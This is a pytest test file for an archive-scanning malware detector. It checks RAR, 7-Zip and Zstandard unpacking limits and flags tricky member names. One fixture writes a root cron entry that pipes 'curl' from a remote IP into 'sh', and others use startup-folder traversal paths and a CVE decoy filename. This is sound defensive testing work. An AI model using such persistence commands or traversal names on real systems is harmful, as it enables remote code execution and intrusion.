"""RAR, 7-Zip and Zstandard files, unpacked in memory by libarchive, and tricks in member names."""
import io
import random
import subprocess
import tarfile
import tempfile
import zipfile
from pathlib import Path

import pytest

from zscan import libarchive
from zscan.archives import Budget, Limits, iter_members
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from rar_samples import NEXT5, NORMAL, SOLID, lines5, rar5
from samples import EICAR, build_rar5, make_zip, zstd_frame

RAR_FILES = Path(__file__).parent / "data" / "rar"
needs_libarchive = pytest.mark.skipif(not libarchive.available("rar"), reason="libarchive not found")


@pytest.fixture(scope="module")
def engine():
    return YaraEngine(community=False)


def scan(engine, tmp_path, name, data, **kw):
    p = tmp_path / name
    p.write_bytes(data)
    return Scanner(engine, **kw).scan_file(p)


def scan_sample(engine, path):
    # The samples are on ZScan's own-file list, so that scans of a checkout stay quiet; here
    # they are scanned like anyone else's files.
    return Scanner(engine, own_hashes=frozenset()).scan_file(RAR_FILES / path)


def members(rep):
    return [c.path.split("!", 1)[1] for c in rep.children]


def titles(rep):
    return [f.title for f in rep.findings]


def make_7z(*blocks, **kw):
    """Each block of files is compressed as a whole, and apart from the others."""
    py7zr = pytest.importorskip("py7zr")
    buf, mode = io.BytesIO(), "w"
    for files in blocks:
        buf.seek(0)
        with py7zr.SevenZipFile(buf, mode, **kw) as z:
            for name, data in files.items():
                z.writestr(data, name)
        mode = "a"
    return buf.getvalue()


def seven(data: bytes, **limits) -> list:
    return list(iter_members(data, "7z", Budget(Limits(**limits))))


# ------------------------------------------------------------------ RAR

@needs_libarchive
def test_eicar_inside_a_rar(engine, tmp_path):
    rar = build_rar5({"readme.txt": b"hi", "tools/eicar.com": EICAR})
    rep = scan(engine, tmp_path, "tools.rar", rar)
    assert rep.file_type == "rar" and members(rep) == ["readme.txt", "tools/eicar.com"]
    assert rep.children[1].verdict == "malicious"
    assert ("Contains malicious file", "tools/eicar.com") in [(f.title, f.detail) for f in rep.findings]


@needs_libarchive
def test_compressed_and_solid_rar5(engine):
    rep = scan_sample(engine, "rar5-solid.rar")
    assert members(rep) == ["stest1.txt", "stest2.txt"] and rep.unscanned == []
    assert all(c.size == 2048 for c in rep.children)


@needs_libarchive
def test_solid_rar3_is_read_as_far_as_libarchive_can(engine):
    rep = scan_sample(engine, "rar3-solid.rar")
    assert members(rep) == ["stest1.txt"]
    assert rep.unscanned == ["stest2.txt: a solid archive of RAR 4 or older, which libarchive unpacks only the "
                             "first file of"]


@needs_libarchive
def test_password_protected_rar(engine):
    # libarchive would hand out the encrypted bytes of stest2.txt as if they were plain text.
    rep = scan_sample(engine, "rar5-psw.rar")
    assert rep.children == [] and rep.verdict == "suspicious"
    assert "Password-protected archive members" in titles(rep)
    rep = scan_sample(engine, "rar5-hpsw.rar")
    assert [f.detail for f in rep.findings] == ["even the member names are encrypted"]


@needs_libarchive
def test_rar_file_copies_are_not_reported_as_unreadable(engine):
    rep = scan_sample(engine, "rar5-dups.rar")
    assert members(rep) == ["stest1.txt"] and rep.unscanned == []     # 8 copies of it, stored as links


@needs_libarchive
def test_split_rar_members_are_noted(engine, tmp_path):
    rar = build_rar5({"a.txt": b"hi", "big.iso": b"start of a big file"}, split_after={"big.iso"})
    rep = scan(engine, tmp_path, "set.part1.rar", rar)
    assert members(rep) == ["a.txt"]
    assert rep.unscanned == ["big.iso: continues in another part of a multi-part archive, not read"]


def test_reading_a_rar_never_starts_a_program_or_writes_a_file(engine, monkeypatch):
    # Calls are recorded rather than raised, since ZScan notes errors and moves on.
    calls = []

    def refuse(*args, **_kw):
        calls.append(args)
        raise OSError("refused by this test")
    for module, name in ((subprocess, "Popen"), (tempfile, "mkstemp")):
        monkeypatch.setattr(module, name, refuse)
    for path in sorted(RAR_FILES.glob("*.rar")):
        rep = scan_sample(engine, path.name)
        assert rep.error is None and rep.skipped is None, (path.name, rep.error, rep.skipped)
    assert calls == []


def test_without_libarchive_rar_names_are_still_checked(engine, tmp_path, monkeypatch):
    monkeypatch.setattr(libarchive, "_load", lambda: None)
    rar = rar5(lines5("../../AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/upd.exe"))
    rep = scan(engine, tmp_path, "invoice.rar", rar)
    assert rep.children == [] and rep.verdict == "suspicious"
    assert "Member name climbs out of the folder it unpacks to" in titles(rep)
    assert rep.unscanned == ["RAR archive: 1 compressed member(s) not scanned (libarchive not found)"]


@needs_libarchive
def test_damaged_rar_does_not_crash(engine, tmp_path):
    rar = build_rar5({"a.txt": b"hello", "b.txt": b"world"})
    rep = scan(engine, tmp_path, "broken.rar", rar[:-30] + b"\xff" * 30)
    assert rep.error is None


# ------------------------------------------------------------------ 7-Zip

@needs_libarchive
def test_eicar_inside_a_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "tools.7z", make_7z({"readme.txt": b"hi" * 100, "bin/eicar.com": EICAR}))
    assert rep.file_type == "7z" and members(rep) == ["readme.txt", "bin/eicar.com"]
    assert rep.verdict == "malicious" and rep.children[1].verdict == "malicious"


@needs_libarchive
def test_zip_inside_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "outer.7z", make_7z({"inner.zip": make_zip({"eicar.com": EICAR})}))
    assert rep.verdict == "malicious"
    assert rep.children[0].children[0].path.endswith("outer.7z!inner.zip!eicar.com")


@needs_libarchive
def test_password_protected_7z(engine, tmp_path):
    rep = scan(engine, tmp_path, "locked.7z", make_7z({"s.txt": b"secret"}, password="pw"))
    assert rep.verdict == "suspicious" and [f.detail for f in rep.findings] == ["1 encrypted, e.g. s.txt"]
    rep = scan(engine, tmp_path, "hidden.7z", make_7z({"s.txt": b"secret"}, password="pw", header_encryption=True))
    assert [f.detail for f in rep.findings] == ["even the member names are encrypted"]
    two = make_7z({"a": b"a" * 1000, "b": b"b" * 1000}, password="pw")
    assert [(m.name, m.encrypted, m.note) for m in seven(two)] == [(name, True, "password-protected") for name in "ab"]
    assert [(m.name, m.encrypted) for m in seven(two, max_work_bytes=1000)] == [("a", True), ("", False), ("b", True)]


@needs_libarchive
def test_the_limits_of_a_7z():
    data = make_7z({name: name.encode() * 1000 for name in "abc"})

    def read(**limits):
        return [(m.name, m.data and len(m.data), m.note, m.bomb) for m in seven(data, **limits)]
    whole = [(name, 1000, None, 0) for name in "abc"]
    assert read(max_members=3) == whole
    assert read(max_members=2) == whole[:2] + [("", None, "only the first 2 members scanned", 0)]
    assert read(max_total_bytes=2500) == whole[:2] + [("c", None, "archive size budget used up, skipped", 0)]
    for kw in {}, {"bomb_bytes": 1001, "max_ratio": 1}, {"bomb_bytes": 1000, "max_ratio": 1000}:
        assert read(max_member_bytes=999, **kw) == [(name, None, "larger than 0 MiB, skipped", 0) for name in "abc"]
    assert {bomb for *_, bomb in read(max_member_bytes=999, bomb_bytes=1000, max_ratio=1)} == {3}


@needs_libarchive
def test_a_member_is_read_no_further_than_asked_for():
    with libarchive.Reader(make_7z({"a": b"a" * 100_000}), "7z") as reader:
        assert next(reader.entries()).read(10) == b"a" * 11


@needs_libarchive
def test_reaching_past_a_huge_solid_member_is_bounded(engine, tmp_path):
    # In a solid archive everything before a member has to be unpacked to reach it.
    data = make_7z({"disk.img": b"\0" * 200_000, "eicar.com": EICAR})
    tight = Limits(max_member_bytes=100_000, max_work_bytes=150_000)
    rep = scan(engine, tmp_path, "backup.7z", data, limits=tight)
    assert rep.children == [] and rep.verdict == "clean"
    assert any("reading on would mean unpacking more than" in u for u in rep.unscanned), rep.unscanned
    assert scan(engine, tmp_path, "backup.7z", data).verdict == "malicious"     # within the default limits


@needs_libarchive
def test_a_7z_member_with_a_wrong_checksum(engine, tmp_path):
    # 7-Zip gives a warning, leaves the file on the disk and goes on.
    not_compressed = [{"id": pytest.importorskip("py7zr").FILTER_COPY}]
    stored = make_7z({"a.txt": b"a harmless text", "eicar.com": EICAR}, filters=not_compressed)
    rep = scan(engine, tmp_path, "a.7z", stored.replace(b"harmless", b"HARMLESS"))
    assert members(rep) == ["a.txt", "eicar.com"] and rep.verdict == "malicious" and rep.unscanned == []
    assert "1, e.g. a.txt: a size or checksum about it is wrong" in [f.detail for f in rep.findings]


@needs_libarchive
def test_a_damaged_block_of_a_7z_does_not_hide_the_next_one(engine, tmp_path):
    # Here 7-Zip gives an error for a.txt and b.txt.
    data = make_7z({"a.txt": b"text " * 100, "b.txt": b"b"}, {"eicar.com": EICAR}, {"c.txt": b"c"})
    rep = scan(engine, tmp_path, "a.7z", data[:32] + b"\x7f" * 8 + data[40:])
    assert members(rep) == ["eicar.com", "c.txt"] and rep.verdict == "malicious"
    assert [u.split(": ")[:2] for u in rep.unscanned] == [["a.txt", "unreadable"], ["b.txt", "unreadable"]]


@needs_libarchive
def test_what_can_be_read_of_a_damaged_7z_member(engine, tmp_path):
    rng = random.Random(1)
    noise, numbers = rng.randbytes(200_000), b"".join(b"%d " % rng.randrange(1000) for _ in range(200_000))
    data = make_7z({"a.bin": EICAR + noise}, {"b.txt": b"b"})
    rep = scan(engine, tmp_path, "a.7z", data[:150_000] + b"\xff" * 5000 + data[155_000:])
    assert members(rep) == ["a.bin", "b.txt"] and rep.verdict == "malicious" and rep.unscanned == []
    data = make_7z({"a.txt": EICAR + b"\n" + numbers}, {"b.txt": b"b"})        # packed in a way that breaks off there
    rep = scan(engine, tmp_path, "a.7z", data[:150_000] + b"\xff" * 5000 + data[155_000:])
    assert members(rep) == ["a.txt", "b.txt"] and 100_000 < rep.children[0].size < 700_000
    assert rep.unscanned == [f"a.txt: only its first {rep.children[0].size:,} bytes could be read"]


@needs_libarchive
def test_7z_names_that_are_not_reached_are_still_checked(engine, tmp_path):
    last = "Invoice.pdf" + " " * 30 + ".exe"
    data = make_7z(*[{f"{i}.txt": b"text " * 20} for i in range(80)], {last: b"MZ"})
    rep = scan(engine, tmp_path, "a.7z", data.replace(data[32:40], b"\x7f" * 8))
    assert members(rep) == [] and "Real file ending pushed out of sight" in titles(rep)
    for kw, more in ({}, 31), ({"max_members": 60}, 10):
        notes = [m.note for m in seven(data.replace(data[32:40], b"\x7f" * 8), **kw) if m.note]
        assert notes[-1].startswith("7-Zip unpacking stopped")
        assert notes[-1].endswith(f"({more} more member(s) not read)")


@needs_libarchive
def test_a_7z_that_cannot_be_read_at_all_is_tried_only_once(monkeypatch):
    opened = []
    monkeypatch.setattr(libarchive, "Reader", lambda *a, real=libarchive.Reader: opened.append(a) or real(*a))
    data = make_7z({"a.txt": b"a"})
    m, = seven(data[:-20] + bytes(20))
    assert m.note.startswith("7-Zip unpacking stopped: ") and len(opened) == 2      # the second time for the names


# ------------------------------------------------------------------ Zstandard

@pytest.mark.skipif(not libarchive.available("zstd"), reason="libarchive without zstd")
def test_eicar_inside_zstd(engine, tmp_path):
    rep = scan(engine, tmp_path, "cache_entry", zstd_frame(b"<html>" * 1000 + EICAR))
    assert rep.file_type == "zstd" and rep.children[0].verdict == "malicious"


@pytest.mark.skipif(not libarchive.available("zstd"), reason="libarchive without zstd")
def test_zstd_is_never_read_past_the_limits(engine, tmp_path):
    rep = scan(engine, tmp_path, "big.zst", zstd_frame(b"a" * 300_000), limits=Limits(max_member_bytes=100_000))
    assert rep.children == [] and any("decompresses to more than" in u for u in rep.unscanned)


@needs_libarchive
def test_a_libarchive_without_zstd_starts_no_program(engine, tmp_path, monkeypatch):
    """It would start whichever program with the name zstd it finds first. On Windows it also looks in the folder that ZScan
    was started in."""
    monkeypatch.setattr(libarchive._load(), "archive_read_support_filter_zstd", lambda archive: -20, raising=False)
    rep = scan(engine, tmp_path, "cache_entry", zstd_frame(EICAR))
    assert rep.children == [] and rep.unscanned == [
        "Zstandard file: contents not scanned (this copy of libarchive can't read it by itself)"]
    with pytest.raises(libarchive.ArchiveError, match="by itself"):
        libarchive.Reader(zstd_frame(EICAR), "zstd").__enter__()


# ------------------------------------------------------------------ tricks in member names

def test_name_tricks_count_once_per_trick(engine, tmp_path):
    z = make_zip({"../a.txt": b"1", "../b.txt": b"2", "ok.txt": b"3"})
    rep = scan(engine, tmp_path, "slip.zip", z)
    hits = [f for f in rep.findings if f.title == "Member name climbs out of the folder it unpacks to"]
    assert [f.detail for f in hits] == ["2 members, e.g. ../a.txt"] and rep.verdict == "suspicious"


def test_absolute_names_in_tar(engine, tmp_path):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        info = tarfile.TarInfo("/etc/cron.d/backdoor")
        payload = b"* * * * * root curl http://203.0.113.9/x | sh\n"
        info.size = len(payload)
        tf.addfile(info, io.BytesIO(payload))
    rep = scan(engine, tmp_path, "update.tar", buf.getvalue())
    assert "Member name is an absolute path" in titles(rep)


def test_names_of_locked_members_are_checked_too(engine, tmp_path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        info = zipfile.ZipInfo("Invoice.pdf .cmd")
        info.flag_bits |= 0x1                  # marked as encrypted
        zf.writestr(info, b"not really encrypted")
    rep = scan(engine, tmp_path, "invoice.zip", buf.getvalue())
    assert "Decoy name with a program behind a space (WinRAR CVE-2023-38831)" in titles(rep)
    assert rep.verdict == "suspicious"


@needs_libarchive
def test_names_past_the_point_where_unpacking_stopped_are_still_checked(engine, tmp_path):
    rar = rar5(lines5("disk.img"), lines5("../../Startup/evil.exe", packed=NEXT5, info=NORMAL | SOLID))
    rep = scan(engine, tmp_path, "backup.rar", rar, limits=Limits(max_member_bytes=1000, max_work_bytes=5000))
    assert rep.children == [] and any("reading on would mean" in u for u in rep.unscanned)
    assert "Member name climbs out of the folder it unpacks to" in titles(rep)
